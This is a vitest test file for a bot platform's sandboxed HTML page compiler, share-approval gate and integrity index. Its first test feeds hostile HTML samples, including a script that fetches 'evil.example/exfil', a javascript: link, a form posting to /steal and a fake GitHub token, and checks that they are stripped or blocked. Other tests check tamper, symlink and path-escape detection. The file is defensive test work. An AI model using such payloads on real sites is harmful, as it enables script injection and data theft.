import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { afterEach, describe, expect, it } from "vitest";
import { BotLibraryIndex } from "../../src/bots/pages/bot-library-index";
import {
  computePageLineDiff,
  computePageShareApprovalDigest,
  type PageApprovalConsumePort,
} from "../../src/bots/pages/page-approval-gate";
import { PageStore } from "../../src/bots/pages/page-store";
import {
  buildStrictMetaCsp,
  canonicalJson,
  compileSandboxedPage,
  escapeHtml,
  PageCompileError,
  sha256Hex,
  verifyCompiledPageBundle,
} from "../../src/bots/pages/sandboxed-page-compiler";
import { openDatabase } from "../../src/db/client";

const tempDirs: string[] = [];

function makeTempHome(): string {
  const dir = mkdtempSync(join(tmpdir(), "afdesk-p45-3b-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

function createRecordingApprovalPort(validDigestSet: Set<string>): {
  port: PageApprovalConsumePort;
  consumed: string[];
} {
  const consumed: string[] = [];
  const usedIds = new Set<string>();
  return {
    consumed,
    port: {
      consumeShareApproval(params) {
        if (usedIds.has(params.approvalId)) {
          return { ok: false, reason: "approval_already_consumed" };
        }
        if (!validDigestSet.has(params.payloadSha256)) {
          return { ok: false, reason: "approval_digest_mismatch" };
        }
        usedIds.add(params.approvalId);
        consumed.push(params.approvalId);
        return { ok: true };
      },
    },
  };
}

describe("P4.5-3B SandboxedPageCompiler, W8 Share Approval & BotLibraryIndex", () => {
  it("compiles html_subset stripping dangerous tags/events/urls, converting links to inert spans, and blocking secrets", () => {
    const bundle = compileSandboxedPage({
      pageId: "page-html-1",
      botId: "bot-cafe",
      version: 1,
      title: "Safe Report",
      sourceKind: "html_subset",
      htmlSource: [
        '<section class="card" onclick="alert(1)">',
        "<script>fetch('https://evil.example/exfil')</script>",
        '<iframe src="https://evil.example"></iframe>',
        '<object data="x"></object><embed src="y"><form action="/steal"><input></form>',
        '<base href="https://evil.example"><meta http-equiv="refresh" content="0;url=evil">',
        '<img src="https://evil.example/tracker.png" alt="remote">',
        '<img src="data:image/png;base64,iVBORw0KGgo=" alt="local">',
        '<a href="https://docs.example/guide">Read Guide</a>',
        '<a href="javascript:alert(2)">Bad Link</a>',
        "</section>",
      ].join(""),
      assets: [],
    });

    expect(bundle.sandboxAttr).toBe("");
    expect(bundle.cspHeader).toContain("default-src 'none'");
    expect(bundle.cspHeader).toContain("img-src data: blob:");
    expect(bundle.cspHeader).toContain(`style-src 'sha256-${bundle.styleSha256}'`);
    expect(bundle.cspHeader).toContain("connect-src 'none'");
    expect(bundle.html).not.toContain("<script");
    expect(bundle.html).not.toContain("<iframe");
    expect(bundle.html).not.toContain("<object");
    expect(bundle.html).not.toContain("<embed");
    expect(bundle.html).not.toContain("<form");
    expect(bundle.html).not.toContain("<base");
    expect(bundle.html).not.toContain("onclick");
    expect(bundle.html).not.toContain("tracker.png");
    expect(bundle.html).toContain("data:image/png;base64,iVBORw0KGgo=");
    expect(bundle.html).toContain('data-inert-href="https://docs.example/guide"');
    expect(bundle.html).toContain('data-inert-href="blocked:unsafe-scheme"');
    expect(bundle.html).toContain(
      `<meta http-equiv="Content-Security-Policy" content="${escapeHtml(buildStrictMetaCsp(bundle.styleSha256))}">`,
    );
    expect(bundle.inertLinks).toHaveLength(2);
    expect(verifyCompiledPageBundle(bundle).ok).toBe(true);
    const metaTamperedHtml = bundle.html.replace("default-src &#39;none&#39;", "default-src *");
    expect(metaTamperedHtml).not.toBe(bundle.html);
    expect(
      verifyCompiledPageBundle({
        ...bundle,
        html: metaTamperedHtml,
        compiledSha256: sha256Hex(metaTamperedHtml),
      }),
    ).toEqual({ ok: false, reason: "meta_csp_missing_or_mismatch" });

    expect(() =>
      compileSandboxedPage({
        pageId: "page-secret",
        botId: "bot-cafe",
        version: 1,
        title: "Leaky Page",
        sourceKind: "html_subset",
        htmlSource: "<p>Token ghp_abcdefghijklmnopqrstuvwxyz123456</p>",
        assets: [],
      }),
    ).toThrow(PageCompileError);
  });

  it("compiles page_blocks_v1 (KpiGrid, DataTable, SvgChart, Callout, TabsCssOnly, SlideDeck cqw)", () => {
    const bundle = compileSandboxedPage({
      pageId: "page-pos-1",
      botId: "bot-cafe",
      version: 1,
      title: "Cafe POS",
      sourceKind: "page_blocks_v1",
      blocksSpec: {
        schemaVersion: "page_blocks_v1",
        title: "Cafe POS Dashboard",
        blocks: [
          {
            kind: "KpiGrid",
            items: [{ id: "rev", label: "Daily Revenue", value: 350, unit: "USD" }],
          },
          {
            kind: "DataTable",
            columns: [
              { key: "date", label: "Date", dataType: "date", filterable: true, sortable: true },
              {
                key: "amount",
                label: "Amount",
                dataType: "number",
                filterable: true,
                sortable: true,
              },
            ],
            maxPreviewRows: 50,
          },
          {
            kind: "SvgChart",
            title: "Sales by Day",
            chartType: "bar",
            points: [
              { label: "Mon", value: 150 },
              { label: "Tue", value: 200 },
            ],
            width: 320,
            height: 120,
          },
          { kind: "Callout", tone: "success", title: "Checked", body: "Totals match POS CSV." },
          {
            kind: "TabsCssOnly",
            tabs: [{ id: "t1", label: "Summary", body: "Two days recorded." }],
          },
          {
            kind: "SlideDeck",
            aspectRatio: "16/9",
            slides: [{ id: "s1", heading: "Highlights", body: "Espresso up 18%" }],
          },
        ],
      },
      dataSnapshot: {
        dateColumn: "date",
        columns: [
          { key: "date", label: "Date", dataType: "date", filterable: true, sortable: true },
          { key: "amount", label: "Amount", dataType: "number", filterable: true, sortable: true },
        ],
        rows: [
          { date: "2026-11-20", amount: 150 },
          { date: "2026-11-21", amount: 200 },
        ],
        declaredKpis: [
          {
            id: "rev",
            label: "Daily Revenue",
            column: "amount",
            op: "sum",
            expectedValue: 350,
            tolerance: 0.01,
          },
        ],
      },
      assets: [],
    });

    expect(bundle.html).toContain("<svg viewBox=");
    expect(bundle.html).toContain('<details class="p45-tab" open>');
    expect(bundle.css).toContain("container-type:inline-size");
    expect(bundle.css).toContain("cqw");
    expect(verifyCompiledPageBundle(bundle).ok).toBe(true);
  });

  it("enforces W8 NULL-safe SQLite CHECK, 11-field share approval, v1 diff vs empty string, ACL, and instant revocation", () => {
    const home = makeTempHome();
    const db = new DatabaseSync(":memory:");
    const store = new PageStore(db, home);

    expect(() =>
      db
        .prepare(
          `INSERT INTO bot_pages (
            page_id, bot_id, owner_id, title, source_kind, current_version,
            approved_version, visibility, allowed_readers_json, share_approval_id, share_approval_digest,
            bundle_path, compiled_sha256, source_sha256, data_snapshot_sha256, assets_sha256,
            style_sha256, compiler_version, created_at, updated_at
          ) VALUES (
            'bad-null-share', 'bot-1', 'owner-1', 'Bypass', 'html_subset', 1,
            NULL, 'link', '[]', NULL, NULL,
            '/tmp/x.json', ?, ?, ?, ?, 'style', 'p45-page-compiler/1', 1, 1
          )`,
        )
        .run("a".repeat(64), "b".repeat(64), "c".repeat(64), "d".repeat(64)),
    ).toThrow(/CHECK constraint failed/i);

    expect(() =>
      db
        .prepare(
          `INSERT INTO bot_pages (
            page_id, bot_id, owner_id, title, source_kind, current_version,
            approved_version, visibility, allowed_readers_json, share_approval_id, share_approval_digest,
            bundle_path, compiled_sha256, source_sha256, data_snapshot_sha256, assets_sha256,
            style_sha256, compiler_version, created_at, updated_at
          ) VALUES (
            'bad-empty-people', 'bot-1', 'owner-1', 'Bypass', 'html_subset', 1,
            1, 'people', '[]', 'apr-1', ?,
            '/tmp/x.json', ?, ?, ?, ?, 'style', 'p45-page-compiler/1', 1, 1
          )`,
        )
        .run("e".repeat(64), "a".repeat(64), "b".repeat(64), "c".repeat(64), "d".repeat(64)),
    ).toThrow(/CHECK constraint failed/i);

    const saved = store.saveCompiledPage({
      ownerId: "owner-1",
      compileInput: {
        pageId: "page-w8",
        botId: "bot-cafe",
        title: "Board Deck",
        sourceKind: "html_subset",
        htmlSource: "<p>Quarter 4 revenue</p>",
        assets: [],
      },
      nowMs: 1000,
    });

    expect(
      store.readPageForViewer({
        pageId: "page-w8",
        viewerId: "alice",
        isOwner: false,
        nowMs: 1001,
      }),
    ).toEqual({ status: 403, ok: false, reason: "page_private" });

    const digestV1 = computePageShareApprovalDigest({
      pageId: saved.record.pageId,
      version: 1,
      baseVersion: 0,
      sourceSha256: saved.record.sourceSha256,
      dataSnapshotSha256: saved.record.dataSnapshotSha256,
      compiledSha256: saved.record.compiledSha256,
      assetsSha256: saved.record.assetsSha256,
      styleSha256: saved.record.styleSha256,
      compilerVersion: saved.record.compilerVersion,
      visibility: "people",
      allowedReaders: ["bob", "alice"],
    });
    const wrongDigest = computePageShareApprovalDigest({
      pageId: saved.record.pageId,
      version: 1,
      baseVersion: 0,
      sourceSha256: saved.record.sourceSha256,
      dataSnapshotSha256: saved.record.dataSnapshotSha256,
      compiledSha256: saved.record.compiledSha256,
      assetsSha256: saved.record.assetsSha256,
      styleSha256: saved.record.styleSha256,
      compilerVersion: saved.record.compilerVersion,
      visibility: "people",
      allowedReaders: ["alice"],
    });
    expect(wrongDigest).not.toBe(digestV1);

    const { port, consumed } = createRecordingApprovalPort(new Set([digestV1]));
    const shared = store.sharePage({
      pageId: "page-w8",
      ownerId: "owner-1",
      visibility: "people",
      allowedReaders: ["bob", "alice", "bob"],
      approvalId: "apr-share-1",
      expiresAt: 5000,
      nowMs: 1100,
      approvalPort: port,
    });
    expect(shared.ok).toBe(true);
    if (!shared.ok) return;
    expect(consumed).toEqual(["apr-share-1"]);
    expect(shared.record.allowedReaders).toEqual(["alice", "bob"]);
    expect(shared.lineDiff.every((h) => h.kind === "added")).toBe(true);
    expect(computePageLineDiff("", saved.bundle.html).length).toBeGreaterThan(0);

    const aliceRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "alice",
      isOwner: false,
      nowMs: 2000,
    });
    expect(aliceRead.status).toBe(200);
    const malloryRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "mallory",
      isOwner: false,
      nowMs: 2000,
    });
    expect(malloryRead).toEqual({ status: 403, ok: false, reason: "reader_not_allowed" });
    const expiredRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "alice",
      isOwner: false,
      nowMs: 5000,
    });
    expect(expiredRead).toEqual({ status: 410, ok: false, reason: "page_share_expired" });

    store.revokePageShare({ pageId: "page-w8", ownerId: "owner-1", nowMs: 2500 });
    const revokedRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "alice",
      isOwner: false,
      nowMs: 2600,
    });
    expect(revokedRead).toEqual({ status: 410, ok: false, reason: "page_share_revoked" });
  });

  it("indexes Pages, Files, and Apps in BotLibraryIndex and detects 1-byte disk tampering as TAMPERED", () => {
    const home = makeTempHome();
    const db = new DatabaseSync(":memory:");
    const store = new PageStore(db, home);
    const saved = store.saveCompiledPage({
      ownerId: "owner-1",
      compileInput: {
        pageId: "page-lib-1",
        botId: "bot-cafe",
        title: "Menu Analysis",
        sourceKind: "html_subset",
        htmlSource: "<p>Latte margin 72%</p>",
        assets: [],
      },
      nowMs: 3000,
    });

    const deliverableFile = join(home, "deliverable.txt");
    writeFileSync(deliverableFile, "verified-csv-bytes", "utf8");
    const deliverableHash = sha256Hex("verified-csv-bytes");

    db.exec(`
      CREATE TABLE bot_deliverables (
        deliverable_id TEXT PRIMARY KEY,
        bot_id TEXT NOT NULL,
        type TEXT NOT NULL,
        receipt_state TEXT NOT NULL,
        artifact_sha256 TEXT NOT NULL,
        vault_ref TEXT NOT NULL,
        bytes INTEGER NOT NULL,
        sealed_at INTEGER
      );
      CREATE TABLE workflow_runs (
        workflow_run_id TEXT PRIMARY KEY,
        workflow_id TEXT NOT NULL,
        bot_id TEXT NOT NULL,
        status TEXT NOT NULL,
        definition_sha256 TEXT NOT NULL,
        updated_at INTEGER NOT NULL
      );
      CREATE TABLE bot_playbooks (
        playbook_id TEXT PRIMARY KEY,
        bot_id TEXT NOT NULL,
        name TEXT NOT NULL,
        status TEXT NOT NULL,
        playbook_sha256 TEXT NOT NULL,
        updated_at INTEGER NOT NULL
      );
    `);
    db.prepare(
      "INSERT INTO bot_deliverables VALUES ('deliv-1', 'bot-cafe', 'csv', 'SEALED', ?, ?, 18, 3100)",
    ).run(deliverableHash, deliverableFile);
    db.prepare(
      "INSERT INTO bot_deliverables VALUES ('deliv-signed', 'bot-cafe', 'csv', 'SIGNED_OFF', ?, ?, 18, NULL)",
    ).run(deliverableHash, deliverableFile);
    db.prepare(
      "INSERT INTO workflow_runs VALUES ('wfrun-1', 'daily-rollup', 'bot-cafe', 'SUCCEEDED', ?, 3200)",
    ).run("f".repeat(64));
    db.prepare(
      "INSERT INTO bot_playbooks VALUES ('pb-1', 'bot-cafe', 'Daily Close Playbook', 'owner_approved', ?, 3300)",
    ).run("e".repeat(64));

    const index = new BotLibraryIndex(db, home);
    const initial = index.query({ botId: "bot-cafe" });
    expect(initial).toHaveLength(5);
    expect(initial.find((e) => e.id === "page-lib-1")?.integrity).toBe("DRAFT");
    expect(initial.find((e) => e.id === "deliv-1")?.integrity).toBe("SEALED");
    expect(initial.find((e) => e.id === "deliv-signed")?.integrity).toBe("DRAFT");
    expect(initial.find((e) => e.id === "wfrun-1")?.integrity).toBe("SEALED");
    expect(initial.find((e) => e.id === "pb-1")?.integrity).toBe("SEALED");
    expect(initial.find((e) => e.id === "pb-1")?.title).toBe("Daily Close Playbook");

    const rawBundle = JSON.parse(readFileSync(saved.record.bundlePath, "utf8")) as { html: string };
    rawBundle.html = rawBundle.html.replace("72%", "99%");
    writeFileSync(saved.record.bundlePath, JSON.stringify(rawBundle), "utf8");
    writeFileSync(deliverableFile, "tampered-csv-bytes", "utf8");

    const afterTamper = index.query({ botId: "bot-cafe" });
    expect(afterTamper.find((e) => e.id === "page-lib-1")?.integrity).toBe("TAMPERED");
    expect(afterTamper.find((e) => e.id === "deliv-1")?.integrity).toBe("TAMPERED");
    expect(afterTamper.find((e) => e.id === "deliv-signed")?.integrity).toBe("TAMPERED");
    expect(
      store.readPageForViewer({
        pageId: "page-lib-1",
        viewerId: "owner-1",
        isOwner: true,
        nowMs: 3500,
      }),
    ).toEqual({ status: 409, ok: false, reason: "compiled_html_hash_mismatch" });
  });

  it("enforces 6-field DB<->bundle hash pinning (including dataSnapshot), blocks symlinks & out-of-home deliverables, and fails closed on past expiresAt or missing v1 bundle", () => {
    const home = makeTempHome();
    const outsideDir = makeTempHome();
    const db = new DatabaseSync(":memory:");
    const store = new PageStore(db, home);

    const v1 = store.saveCompiledPage({
      ownerId: "owner-1",
      compileInput: {
        pageId: "page-pin-1",
        botId: "bot-cafe",
        title: "Pinned Snapshot",
        sourceKind: "html_subset",
        htmlSource: "<p>Sales v1</p>",
        dataSnapshot: {
          columns: [
            {
              key: "amount",
              label: "Amount",
              dataType: "number",
              filterable: true,
              sortable: true,
            },
          ],
          rows: [{ amount: 100 }],
          declaredKpis: [],
        },
        assets: [],
      },
      nowMs: 1000,
    });

    const pastShare = store.sharePage({
      pageId: "page-pin-1",
      ownerId: "owner-1",
      visibility: "link",
      allowedReaders: [],
      approvalId: "apr-past",
      expiresAt: 1000,
      nowMs: 1000,
      approvalPort: createRecordingApprovalPort(new Set()).port,
    });
    expect(pastShare).toEqual({ ok: false, reason: "expires_at_must_be_in_future" });

    const forged = JSON.parse(readFileSync(v1.record.bundlePath, "utf8")) as {
      dataSnapshot: {
        columns: unknown[];
        rows: Array<{ amount: number }>;
        declaredKpis: unknown[];
      };
      dataSnapshotSha256: string;
    };
    forged.dataSnapshot.rows = [{ amount: 999999 }];
    forged.dataSnapshotSha256 = sha256Hex(canonicalJson(forged.dataSnapshot));
    writeFileSync(v1.record.bundlePath, JSON.stringify(forged), "utf8");

    expect(
      store.readPageForViewer({
        pageId: "page-pin-1",
        viewerId: "owner-1",
        isOwner: true,
        nowMs: 1500,
      }),
    ).toEqual({ status: 409, ok: false, reason: "data_snapshot_sha256_mismatch" });

    const outsideSecret = join(outsideDir, "outside.txt");
    writeFileSync(outsideSecret, "secret-outside", "utf8");
    db.exec(`
      CREATE TABLE bot_deliverables (
        deliverable_id TEXT PRIMARY KEY,
        bot_id TEXT NOT NULL,
        type TEXT NOT NULL,
        receipt_state TEXT NOT NULL,
        artifact_sha256 TEXT NOT NULL,
        vault_ref TEXT NOT NULL,
        bytes INTEGER NOT NULL,
        sealed_at INTEGER
      );
    `);
    db.prepare(
      "INSERT INTO bot_deliverables VALUES ('deliv-escape', 'bot-cafe', 'csv', 'SEALED', ?, ?, 14, 1600)",
    ).run(sha256Hex("secret-outside"), outsideSecret);

    const index = new BotLibraryIndex(db, home);
    const indexed = index.query({ botId: "bot-cafe" });
    expect(indexed.find((e) => e.id === "page-pin-1")?.integrity).toBe("TAMPERED");
    expect(indexed.find((e) => e.id === "page-pin-1")?.tamperReason).toBe(
      "data_snapshot_sha256_mismatch",
    );
    expect(indexed.find((e) => e.id === "deliv-escape")?.integrity).toBe("TAMPERED");
    expect(indexed.find((e) => e.id === "deliv-escape")?.tamperReason).toBe("path_outside_root");

    const v2 = store.saveCompiledPage({
      ownerId: "owner-1",
      compileInput: {
        pageId: "page-pin-1",
        botId: "bot-cafe",
        title: "Pinned Snapshot v2",
        sourceKind: "html_subset",
        htmlSource: "<p>Sales v2</p>",
        assets: [],
      },
      nowMs: 2000,
    });
    rmSync(v1.record.bundlePath, { force: true });
    const v2Digest = computePageShareApprovalDigest({
      pageId: v2.record.pageId,
      version: 2,
      baseVersion: 1,
      sourceSha256: v2.record.sourceSha256,
      dataSnapshotSha256: v2.record.dataSnapshotSha256,
      compiledSha256: v2.record.compiledSha256,
      assetsSha256: v2.record.assetsSha256,
      styleSha256: v2.record.styleSha256,
      compilerVersion: v2.record.compilerVersion,
      visibility: "link",
      allowedReaders: [],
    });
    const shareMissingPrev = store.sharePage({
      pageId: "page-pin-1",
      ownerId: "owner-1",
      visibility: "link",
      allowedReaders: [],
      approvalId: "apr-v2-missing-prev",
      expiresAt: 9000,
      nowMs: 2100,
      approvalPort: createRecordingApprovalPort(new Set([v2Digest])).port,
    });
    expect(shareMissingPrev).toEqual({
      ok: false,
      reason: "previous_version_bundle_missing_or_tampered",
    });

    rmSync(v2.record.bundlePath, { force: true });
    symlinkSync(outsideSecret, v2.record.bundlePath);
    expect(
      store.readPageForViewer({
        pageId: "page-pin-1",
        viewerId: "owner-1",
        isOwner: true,
        nowMs: 2200,
      }),
    ).toEqual({ status: 409, ok: false, reason: "symlink_segment_forbidden" });
  });

  it("queries BotLibraryIndex cleanly against real Drizzle openDatabase(':memory:') schema", () => {
    const home = makeTempHome();
    const database = openDatabase(":memory:");
    try {
      const db = database.client;
      const nowMs = 5000;
      const soulSha = sha256Hex("soul-v1");
      db.prepare(
        `INSERT INTO provider_bindings (binding_id, harness, model, auth_mode, vault_ref, endpoint)
         VALUES ('bind-drizzle', 'claude-code', 'claude-sonnet-4-6', 'host_cli_login', NULL, NULL)`,
      ).run();
      db.prepare(
        `INSERT INTO bots (
          bot_id, slug, display_name, kind, role, soul_sha256, autonomy_level, exec_tier,
          binding_id, policy_epoch, state, parent_bot_id, expires_at, created_at, updated_at
        ) VALUES ('bot-drizzle', 'bot-drizzle', 'Drizzle Bot', 'specialist', 'ops', ?, 0, 1, 'bind-drizzle', 1, 'active', NULL, NULL, ?, ?)`,
      ).run(soulSha, nowMs, nowMs);
      db.prepare(
        `INSERT INTO bot_runs (
          run_id, bot_id, domain, parent_run_id, chain_id, routine_id, studio_id,
          root_principal, taint, authority_ceiling, policy_epoch, state,
          consecutive_failures, token_budget, tokens_used, last_event_seq, last_event_sha256,
          created_at, updated_at, finished_at
        ) VALUES ('run-drizzle-1', 'bot-drizzle', 'custom', NULL, 'chain-1', NULL, NULL, 'owner', 0, 1, 1, 'DONE', 0, 10000, 0, 0, ?, ?, ?, ?)`,
      ).run("0".repeat(64), nowMs, nowMs, nowMs);

      const vaultDir = join(home, "deliverables", "sha256");
      mkdirSync(vaultDir, { recursive: true });
      const payload = "col1,col2\n1,2\n";
      const payloadSha = sha256Hex(payload);
      writeFileSync(join(vaultDir, payloadSha), payload, "utf8");

      db.prepare(
        `INSERT INTO bot_deliverables (
          deliverable_id, run_id, bot_id, step_id, issuer, type, artifact_sha256, bytes,
          vault_ref, receipt_state, required, validators_json, validators_sha256,
          signoff_required, signoff_approval_id, external_effect_ref, superseded_by,
          sealed_sha256, sealed_at
        ) VALUES ('deliv-sealed', 'run-drizzle-1', 'bot-drizzle', NULL, 'bot', 'csv', ?, ?, ?, 'SEALED', 1, NULL, NULL, 0, NULL, NULL, NULL, ?, ?)`,
      ).run(
        payloadSha,
        Buffer.byteLength(payload, "utf8"),
        `sha256:${payloadSha}`,
        "a".repeat(64),
        nowMs + 10,
      );

      db.prepare(
        `INSERT INTO bot_deliverables (
          deliverable_id, run_id, bot_id, step_id, issuer, type, artifact_sha256, bytes,
          vault_ref, receipt_state, required, validators_json, validators_sha256,
          signoff_required, signoff_approval_id, external_effect_ref, superseded_by,
          sealed_sha256, sealed_at
        ) VALUES ('deliv-signed-only', 'run-drizzle-1', 'bot-drizzle', NULL, 'bot', 'csv', ?, ?, ?, 'SIGNED_OFF', 1, NULL, NULL, 1, 'apr-1', NULL, NULL, NULL, NULL)`,
      ).run(payloadSha, Buffer.byteLength(payload, "utf8"), `sha256:${payloadSha}`);

      db.prepare(
        `INSERT INTO workflow_runs (
          workflow_run_id, workflow_id, definition_version, definition_sha256, bot_id,
          status, step_count, completed_steps, current_step_index, state_seq,
          state_json, state_sha256, taint, authority_ceiling, policy_epoch, created_at, updated_at
        ) VALUES ('wfrun-drizzle-1', 'wf-close', 1, ?, 'bot-drizzle', 'SUCCEEDED', 1, 1, 1, 1, '{}', ?, 0, 1, 1, ?, ?)`,
      ).run("b".repeat(64), sha256Hex("{}"), nowMs, nowMs + 20);

      db.prepare(
        `INSERT INTO bot_playbooks (
          playbook_id, bot_id, name, revision, status, parameters_json, steps_json,
          playbook_sha256, last_dry_run_status, dry_run_revision, approval_id,
          supervised_first_run_completed, created_at, updated_at
        ) VALUES ('pb-drizzle-1', 'bot-drizzle', 'Close Books', 1, 'owner_approved', '[]', '[]', ?, 'passed', 1, 'apr-pb-1', 0, ?, ?)`,
      ).run("c".repeat(64), nowMs, nowMs + 30);

      const pageStore = new PageStore(db, home);
      pageStore.saveCompiledPage({
        ownerId: "owner-1",
        compileInput: {
          pageId: "page-drizzle-1",
          botId: "bot-drizzle",
          title: "Executive Summary",
          sourceKind: "html_subset",
          htmlSource: "<p>All green</p>",
          assets: [],
        },
        nowMs: nowMs + 40,
      });

      const index = new BotLibraryIndex(db, home);
      const entries = index.query({ botId: "bot-drizzle" });
      expect(entries).toHaveLength(5);
      expect(entries.find((e) => e.id === "deliv-sealed")?.integrity).toBe("SEALED");
      expect(entries.find((e) => e.id === "deliv-signed-only")?.integrity).toBe("DRAFT");
      expect(entries.find((e) => e.id === "wfrun-drizzle-1")?.integrity).toBe("SEALED");
      expect(entries.find((e) => e.id === "pb-drizzle-1")?.integrity).toBe("SEALED");
      expect(entries.find((e) => e.id === "pb-drizzle-1")?.title).toBe("Close Books");
      expect(entries.find((e) => e.id === "page-drizzle-1")?.integrity).toBe("DRAFT");
    } finally {
      database.close();
    }
  });
});
